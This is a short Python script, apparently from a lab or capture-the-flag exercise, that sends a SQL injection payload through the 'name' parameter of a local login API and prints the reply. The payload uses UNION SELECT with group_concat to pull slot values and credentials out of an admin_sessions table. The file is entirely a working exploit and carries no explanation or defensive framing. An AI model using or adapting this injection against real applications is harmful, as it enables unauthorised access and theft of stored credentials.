import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# 1-column SELECT, so concatenate
n = "' UNION SELECT (SELECT group_concat(slot1||':'||slot2||':'||credential, ' | ') FROM admin_sessions)--"
url = f"{base}/api/login?user={quote('test')}&name={quote(n)}"
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"body={body!r}")
except Exception as e:
    print(f"ERROR: {e}")

